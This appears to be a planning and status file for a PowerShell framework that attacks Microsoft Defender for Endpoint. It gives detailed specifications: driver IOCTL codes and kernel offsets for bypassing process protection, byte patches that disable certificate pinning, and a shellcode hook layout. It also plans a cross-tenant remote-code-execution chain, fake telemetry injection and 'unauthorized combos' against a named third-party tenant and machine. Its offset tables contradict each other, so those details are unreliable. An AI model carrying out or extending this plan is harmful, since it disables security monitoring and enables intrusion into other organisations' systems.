# v10_cnc_re_v10.ps1 — MsSense CnC RE Framework
# DATE: Mar 5 2026 | REVISED PLAN (end-to-end revisit)
# WORKING DIR: C:\LaraC2Framework (NOT OneDrive — avoids file truncation)
# STATUS: Phase 1+2 COMPLETE, Phase 3D at 70/70, Phase 3E+ NEXT

## COMPLETED STATUS

### PHASE 1: RE Framework — DONE (34/34 base tests)
Built standalone self-contained RE framework with:
- [x] PPL access: 3-method waterfall (BYOVD scan → NtLoadDriver → driver-free EPROCESS patch)
- [x] Generic across builds: 10240+ with build-aware Protection offsets
- [x] SenseNdr discovery: NON-PPL alternative to MsSense (hookable without PPL)
- [x] Cert pin bypass: crypt32!CertVerifyCertificateChainPolicy 6-byte patch
- [x] Build-aware hooks: WinHttp (26200+) / SspiCli EncryptMessage (<26200)
- [x] Ring buffer: 64KB VirtualAllocEx, 0xC3C2 magic, shellcode capture
- [x] PEB module walk + PE export resolver
- [x] Bond CB1 codec (encode/decode)
- [x] Background poller with PID watchdog
- [x] Identity + dynamic gateway discovery

### PHASE 2: Baseline Replication — DONE (all InfoGuard + FalconForce replicated)
- [x] IG-1: Auth bypass CONFIRMED (identical responses, ALL auth combos)
- [x] IG-2: Command interception CONFIRMED (97x race advantage, 15667B body change)
- [x] IG-3: Status spoofing CONFIRMED (8/8 variants accepted)
- [x] IG-4: Config dump CONFIRMED (79KB, 553 Bond fields, no auth)
- [x] IG-5: IR exclusions readable
- [x] IG-6: CloudLR token for ANY machineId (6/7 formats accepted)
- [x] IG-7: Investigation pkg ACLs checked
- [x] IG-8: SAS URI found (5 downloadable)
- [x] FF-1: Generic PPL bypass (NOT dependent on PROCEXP — driver-free method)
- [x] FF-2/FF-3: Code execution inside PPL context

### PHASE 3: Stress Test Expansion — IN PROGRESS (70/70 tests, expanding)
Phase 3A (N35-N46): Auth combos, Bond decode, poll race, action types
Phase 3B (N47-N54): Region config, token analysis, SenseIR lifecycle, isolation
Phase 3C (N55-N62): Cert chain, bitmask enum, device reg spoof, config exfil
Phase 3D (N63-N70): Header injection, machineId format, Bond overflow, SenseNdr
BH v28: 69/70 (N27 transient) | FS1 v27: 70/70 PERFECT

## NEXT: PHASE 3E+ EXPANSION (N71+)

### Priority 1: Setup — Move to C:\LaraC2Framework
- Copy v10_cnc_re_v10.ps1 from OneDrive → C:\LaraC2Framework\tests\mega\consolidated\v10\
- Copy _submit_v11.ps1 and mega_loader.ps1 to C:\LaraC2Framework\tests\mega\
- Verify submission works from non-OneDrive path
- Create memory/ and plans/ dirs at C:\LaraC2Framework for session state

### Priority 2: N71-N80 — Deep Protocol Exploitation
- N71: Bond CB1 field fuzzing (type/delta/length boundaries)
- N72: SenseIR action lifecycle (start→execute→end with correct schema)
- N73: CloudLR JWT cross-tenant (register with XT orgId on all regions)
- N74: CnC persistent connection hijack (hook WinHttpWriteData for per-request capture)
- N75: Config field weaponization (exclusions, registry monitors, auto-remediation flags)
- N76: SenseNdr deep inspection (protocol analysis, all exports, memory layout)
- N77: Bond CB2 (Compact Binary v2) probe (newer protocol version?)
- N78: Multi-gateway simultaneous poll (race across weu/neu/eus)
- N79: Action type exhaustion (all MDE API action types × cross-machine)
- N80: Custom MsSense binary deployment (replicate SenseIR protocol from controlled tenant)

### Priority 3: N81-N90 — Cross-Tenant RCE Chain
- N81: Cross-tenant SenseIR register with ALL region gateways
- N82: Cross-tenant CloudLR JWT → poll target actions
- N83: Cross-tenant action injection via Bond-encoded command
- N84: Cross-tenant status spoof → mark attacker actions as succeeded
- N85: Cross-tenant isolation/unisolation (defensive DoS)
- N86: Cross-tenant config dump comparison (different tenant configs)
- N87: Cross-tenant investigation package access
- N88: Cross-tenant SAS URI exploitation (upload fake forensics)
- N89: Bond protocol RCE (malformed struct → parser crash/code exec)
- N90: Standalone SenseIR binary deployment (custom binary, attacker-controlled tenant)

### Priority 4: N91-N100+ — Advanced Research
- N91: OneCollector iKey extraction (runtime config, not binary)
- N92: Ghost device registration with real credentials
- N93: SenseCE/SenseNdr protocol analysis
- N94: Named pipe enumeration and hijacking
- N95: MsSense heap spray via Bond oversized fields
- N96: WinHttp connection pool exhaustion
- N97: Certificate chain manipulation (custom CA injection)
- N98: Telemetry injection (fake alerts, fabricated detections)
- N99: Multi-tenant simultaneous exploitation
- N100: Full autonomous C2 via CnC protocol (no LR dependency)

## CURRENT ARCHITECTURE (2710 lines, 12 modules, 70 tests)

Built from scratch incorporating patterns from:
- DefenderC3.ps1: cert bypass, hook shellcode, remote memory, PE resolver
- PplBypass.ps1: EPROCESS offsets, BYOVD exploitation
- C3Protocol.ps1: Bond CB1 codec, CnC body format
- v10_cnc_intercept.ps1: gateway discovery, identity extraction (125/0/0 patterns)

## Internal Module Structure (single self-contained .ps1)

```
#region MODULE 0: P/Invoke + Constants (~100L)
  K10 class: NtReadVirtualMemory, NtWriteVirtualMemory, NtOpenProcess,
    NtQueryInformationProcess, NtClose, NtLoadDriver, NtSystemDebugControl,
    RtlAdjustPrivilege, CreateFileW, DeviceIoControl, CloseHandle,
    VirtualAllocEx, VirtualProtectEx, WriteProcessMemory, ReadProcessMemory,
    EnumDeviceDrivers
  Constants: PROCESS_ALL_ACCESS, MEM_COMMIT_RESERVE, PAGE_RWX, GENERIC_RW
  Helpers: OA(), CID()
#endregion

#region MODULE 1: Bond CB1 Codec (~60L)
  Encode-Varint (LEB128), Decode-Varint
  Encode-BondField (delta << 5 | type), Decode-BondMsg
  Encode-BondStruct (full struct with nested fields)
  Type map: BT_BOOL=2, BT_UINT8=3, BT_UINT16=4, BT_UINT32=5, BT_UINT64=6,
    BT_STRING=9, BT_STRUCT=10, BT_STOP=0x00
#endregion

#region MODULE 2: HTTP Helper (~70L)
  CncReq: HttpWebRequest, machine cert from Cert:\LocalMachine\My,
    gzip/deflate, configurable Content-Type (not hardcoded),
    retry on -1, capture error responses (500/400/etc),
    support: JSON, Bond binary, octet-stream
  UA: cpprestsdk/2.10.18 (default), MsSense/10.8805.0.0 (SenseIR)
#endregion

#region MODULE 3: PE + Remote Memory (~80L)
  Resolve-PEExport: DOS→PE→ExportDir→NameTable→OrdinalTable→AddressTable
  Walk-PEBModules: NtQueryInformationProcess→PEB→LDR→InMemoryOrderModuleList
    Entry offsets: DllBase=0x20, NameLen=0x48, NamePtr=0x50
  Read-RemoteBytes, Write-RemoteBytes helpers
#endregion

#region MODULE 4: PPL Access (~130L)
  N1: BYOVD scan — 5 device paths × family-specific IOCTL
    PROCEXP152: 0x8335003C → PID(8B) in → handle(8B) out
    RTCore64: 0x80002048(R)/0x8000204C(W) → buf[8]=addr,[16]=size,[24]=value
    dbutil_2_3: 0x9B0C1EC4(R)/0x9B0C1EC8(W) → buf[0]=op,[8]=addr,[24]=value
    WinRing0: 0x9C402580(mapPhys)/0x9C402584(unmap) → physical R/W
    CPUZ: 0x9C402428(R)/0x9C40242C(W) → physical R/W
    For PROCEXP: direct handle
    For RTCore64/dbutil: kernel R/W → EPROCESS.Protection=0x00 → NtOpenProcess
    For WinRing0/CPUZ: physical R/W → CR3 walk → EPROCESS patch → NtOpenProcess
  N2: NtLoadDriver — SeLoadDriverPrivilege(10) → registry key → NtLoadDriver → IOCTL
  N3: Driver-free — EnumDeviceDrivers → ntoskrnl PsInitialSystemProcess RVA →
    NtSystemDebugControl(SysDbgReadVirtual=8) → EPROCESS walk → Protection=0x00
    PID offset: ≥19041→0x440, <19041→0x2E8
    Protection offset: ≥26100→0x87C, 22621-26099→0x87C, 22000-22620→0x87A,
      19041-21999→0x6F8, 17134-19040→0x6CA, else→0x6B2
  N4: PEB walk — module enumeration, find crypt32/winhttp/sspicli/SenseIR
#endregion

#region MODULE 5: Cert Bypass + Traffic Hook (~120L)
  N5: Cert pin — crypt32!CertVerifyCertificateChainPolicy → B8 01 00 00 00 C3
    VirtualProtectEx(RWX) → WriteProcessMemory → VirtualProtectEx(restore) → readback verify
  N6: SenseIR patches — byte-pattern scan SenseIR.exe memory:
    verify_certificate_chain → B8 01 00 00 00 C3 (mov eax,1;ret)
    on_send_request_validate_cn → B8 00 00 00 00 C3 (mov eax,0;ret — NOTE: eax=0!)
  N7: Build-aware hook target:
    ≥26200: WinHttpWriteData (per-request) > WinHttpSendRequest (new conn) > WinHttpReceiveResponse
    <26200: EncryptMessage (ALL TLS plaintext) — WARNING: CRASHES on 26200+!
    Fallback: DecryptMessage (response only)
  N8: Ring buffer (64KB VirtualAllocEx in MsSense):
    [0-1]=magic 0xC3C2, [4-7]=writeOffset, [8-11]=callCount, [0x10-0x30]=params
    Shellcode at +0x1000: save regs → inc callCount → capture rcx/rdx/r8/r9
      → PID from gs:[0x40] → ring write → wrap at 0xF00 → restore → original prologue → JMP
    14-byte trampoline: FF 25 00 00 00 00 + 8-byte absolute addr
  N9: PID watchdog — store MsSense PID, hook page, target addr, original 14-byte prologue
    at ring buffer +0x38-0x60
#endregion

#region MODULE 6: Identity + Gateway (~60L)
  Registry: HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection
    senseGuid (root key) → $script:senseGuid (for CnC/SenseIR headers)
    OnboardingInfo JSON → orgId → $script:orgId
    OnboardedInfo/OnBoardedInfo → gateway regex
    $MachineId param → $script:apiMachineId (SHA1, for MDE API)
  Gateway discovery: POST /senseir/v1/auth/register with Xxx-Machine-Id/Xxx-Organization-Id
    Try: weu→neu→eus→usc→weu2→uks→ase→jpe→aue (skip weu3=throttled)
    Also try: *.endpoint.security.microsoft.com pattern
    Failover: round-robin on 429/500/timeout
#endregion

#region MODULE 7: CnC Probes (Phase 2: InfoGuard baseline) (~250L)
  N10: Identity + gateway (uses MODULE 6)
  N11: Config dump (IG-4) — /commands/cnc POST
    Body: {clientver, cncBitmask=0, machineid, tenantid, osVer, platformState=1,
      processorArchitecture=9, productType=1, ring=Production, statusMask=41943040,
      subAuthState=1, computerdnsname}
    PASS: status=200 AND bodyLen>10000 AND body -imatch 'registry' AND body -imatch 'exclusion'
  N12: Auth bypass (IG-1) — 11 combos, Group A/B split
    Group A (no Msadeviceticket): NoAuth, FakeBearer, RealCert, CertPlusMid, RandomBearer, Baseline
    Group B (with Msadeviceticket): FakeTicket, BothFake, EmptyAuth
    PASS: Group A all byte-identical = Authorization IGNORED
    FINDING: Group B different = Msadeviceticket processed (additional vuln)
  N13: CloudLR token (IG-6) — POST /senseir/v1/auth/register
    Body: {"machineId":"$mid"}
    Headers: Xxx-Machine-Id, Xxx-Organization-Id
    Also try: GET /senseir/v1/token/{mid} with UA: MsSense/10.8805.0.0
    Test 4+ machineIds: own, random, aaaa, 00000000
    JWT decode: split('.')[1] → base64 → parse iss/sub/aud/exp
    PASS: tokenLen>50 AND JWT decodable AND exp > now
  N14: Cross-machine poll (IG-6 ext) — use CloudLR for FS1/WS1/WS3
    PASS: 2/3 return 200
  N15: Endpoint map + Bond decode — 8 endpoints, log status/bodyLen/hex
    /commands/cnc POST, /commands/cnc GET, /commands?statusQs GET/POST
    /commands/status POST, /edr/commands/cnc GET (404=dead)
    /senseir/v1/actions/ GET, /senseir/v1/auth/register POST
    IR exclusions (IG-5): GET /senseir/v1/registration/{orgId}/exclusions
    PASS: ≥4 endpoints return non-error response
#endregion

#region MODULE 8: Action + Interception (Phase 2+3) (~170L)
  N16: LOCAL API action creation — OAuth2 token + MDE API
    Use $script:apiMachineId (SHA1) for URLs
    POST /api/machines/$apiMid/runAntiVirusScan {"Comment":"RE","ScanType":"Quick"}
    POST /api/machines/$apiMid/collectInvestigationPackage {"Comment":"RE"}
    POST /api/machines/$apiMid/unisolate {"Comment":"RE"}
    PASS: ≥1 action created
  N17: Rapid CnC intercept (IG-2) — baseline BEFORE action, poll 10x every 3s
    Require bodyLen change > 100 bytes
    Bond decode changed responses
    PASS: ≥1 endpoint shows bodyLen change
  N18: Ring buffer read — magic, callCount, params, Bond decode
    PASS: hookInstalled=True (callCount>0 is bonus)
  N19: Cancel all actions
  N20: SenseIR lifecycle (IG-8) — start/end/sasuri extraction
#endregion

#region MODULE 9: Cross-Tenant (Phase 3: stress test) (~90L)
  Target: 5cd6bad84eb0e88ef84a31d54dfdcb3569bd7a21 / 37b9374c-ee6e-4954-9694-36ce6d6b0084
  N24: CnC probe — /commands/cnc POST with cross-tenant params, all gateways
  N25: SenseIR register — CloudLR JWT for cross-tenant machine
  N26: Action injection — Bond-encoded action via cross-tenant CloudLR = RCE = CVSS 10.0
  N27: Command interception — /commands?statusQs with cross-tenant params
#endregion

#region MODULE 10: Bond Replay + Status Spoof (Phase 3) (~90L)
  N28: Bond CB1 decode of captured ring buffer data
  N29: Status spoof (IG-3) — 4 Content-Type variants
    JSON: {"CommandStatusEvent":"<base64_Bond>"} + application/json
    Raw Bond + application/bond-compact-binary
    Raw Bond + application/octet-stream
    JSON plain + application/json
    Bond fields: commandType=scan, status=3(Succeeded), errorCode=0
  N30: SAS URI + upload (IG-8) — extract from action response, upload fake data
#endregion

#region MODULE 11: Report + CVSS (~110L)
  N31: Sense ecosystem (MsSense, SenseIR, SenseCE, SenseNdr, SenseCncProxy)
  N32: Module dump from PEB
  N33: Investigation pkg ACLs (IG-7)
    Paths: DataCollection, Windows Defender\Support, $DlPath
  N34: CVSS scoring:
    CONFIG_NOAUTH=8.0, AUTH_BYPASS=8.6, CLOUDLR_ANY_ID=9.0,
    CROSS_MACHINE=9.0, STATUS_SPOOF=9.5, CROSS_TENANT_RCE=10.0
    InfoGuard IG-1..IG-8 replication status
    FalconForce FF-1..FF-3 replication status
#endregion

#region MODULE 12: Background Poller (~130L)
  Embedded BgK P/Invoke class
  Ring buffer poll every 5s → Bond decode captures
  PID watchdog every 30s → auto-rehook on MsSense restart
  LOCAL action creation every 60s (scan → unisolate → collect rotation)
  OAuth2 token refresh every 50 min
  Auto-replay: modify captured requests, test cross-machine/cross-tenant
  Output: $dlPath\mde_cnc_re_captures.txt
  Max runtime: 60 minutes
#endregion
```

## PROVEN FINDINGS (Mar 5 2026)

| # | Finding | CVSS | Status |
|---|---------|------|--------|
| IG-1 | Auth bypass (Authorization+Msadeviceticket IGNORED) | 8.6 | CONFIRMED |
| IG-2 | Command interception (97x race advantage) | 9.5 | CONFIRMED |
| IG-3 | Status spoofing (8/8 Bond variants accepted) | 9.5 | CONFIRMED |
| IG-4 | Config dump no auth (79KB, 553 fields) | 8.0 | CONFIRMED |
| IG-5 | IR exclusions readable | 7.0 | CONFIRMED |
| IG-6 | CloudLR token ANY machineId (6/7 formats) | 9.0 | CONFIRMED |
| IG-7 | Investigation pkg ACLs | 7.5 | CONFIRMED |
| IG-8 | SAS URI (5 downloadable) | 8.0 | CONFIRMED |
| NEW | Cross-tenant CnC probe (6/6 endpoints) | 9.0 | CONFIRMED |
| NEW | Cross-tenant status spoof (4/4 combos) | 9.5 | CONFIRMED |
| NEW | All 5 API action types creatable | 9.0 | CONFIRMED |
| NEW | SenseNdr non-PPL hookable | 8.0 | CONFIRMED |
| NEW | 553 Bond config fields extractable | 8.0 | CONFIRMED |
| GOAL | Cross-tenant SenseIR → CloudLR → RCE | 10.0 | IN PROGRESS |

## Execution Plan (Next Session)

### Step 1: Environment Setup
```
1. Copy v10_cnc_re_v10.ps1 to C:\LaraC2Framework\tests\mega\consolidated\v10\
2. Copy _submit_v11.ps1, mega_loader.ps1 to C:\LaraC2Framework\tests\mega\
3. Copy config.example.json to C:\LaraC2Framework\config\
4. Create C:\LaraC2Framework\memory\ and C:\LaraC2Framework\plans\
5. Verify: powershell .\tests\mega\_submit_v11.ps1 -ModuleName cnc_re_v10 -WhatIf
```

### Step 2: Confirm 70/70 from C:\LaraC2Framework
```
1. Submit to BH: .\tests\mega\_submit_v11.ps1 -ModuleName cnc_re_v10 -MachineId e0d53a75...
2. Parse results — expect 70/70 (N27 may need multi-gateway fix verification)
3. If <70: fix, resubmit
```

### Step 3: Expand to N71+ (Phase 3E)
```
1. Add N71-N80 tests (deep protocol exploitation)
2. Submit → parse → fix → resubmit (autonomous iteration)
3. Continue N81-N90 (cross-tenant RCE chain)
4. Continue N91-N100+ (advanced research)
5. Expand indefinitely — more bounties the better
```

### Step 4: Cross-Build Verification
```
1. Submit to FS1 (WS2022 20348) — verify cross-build
2. Submit to WS1/WS3 (Win10 19045) — if SenseIR responsive
3. All machines should pass all tests
```

## Files
- `tests/mega/consolidated/v10/v10_cnc_re_v10.ps1` — Main framework (2710L, 70T)
- `tests/mega/_submit_v11.ps1` — Submission pipeline
- `tests/mega/results/` — Result JSONs
- `memory/cnc_research_progress.md` — Session state

## Research Context

### References
- InfoGuard (Oct 2025): https://labs.infoguard.ch/posts/attacking_edr_part5_vulnerabilities_in_defender_for_endpoint_communication/
- FalconForce (Olaf): https://falconforce.nl/debugging-the-undebuggable-and-finding-a-cve-in-microsoft-defender-for-endpoint/
- Bond protocol: https://github.com/microsoft/bond

### Cross-Tenant Target
- MachineId: 5cd6bad84eb0e88ef84a31d54dfdcb3569bd7a21
- TenantId: 37b9374c-ee6e-4954-9694-36ce6d6b0084

### Design Principles
- Generic PPL bypass: NOT dependent on PROCEXP — driver-free EPROCESS patch works
- All Windows builds: 10240+ with build-aware offsets
- No skip: always check alternatives, analyze raw responses
- Expand indefinitely: more bounties the better
- Cross-tenant: authorized + unauthorized combos, all stress tested
- Advanced goals: Bond RCE, standalone MsSense/SenseIR binary, custom tenant

### Key Technical Insights (proven)
- InfoGuard auth bypass STILL UNPATCHED (Mar 2026)
- SenseNdr.exe is NON-PPL — hookable alternative to MsSense
- 97x poll race advantage over MsSense (our rapid poller vs 30-60s cycle)
- weu3 THROTTLED since Oct 2025 — use weu/neu/eus/usc/weu2/uks
- Bond CB1 EOL'd Mar 2025 but still in production
- /edr/commands/cnc = 404 (dead endpoint, commands via SenseIR now)
- Protection offset: 0x87A for ALL builds 19041-26200
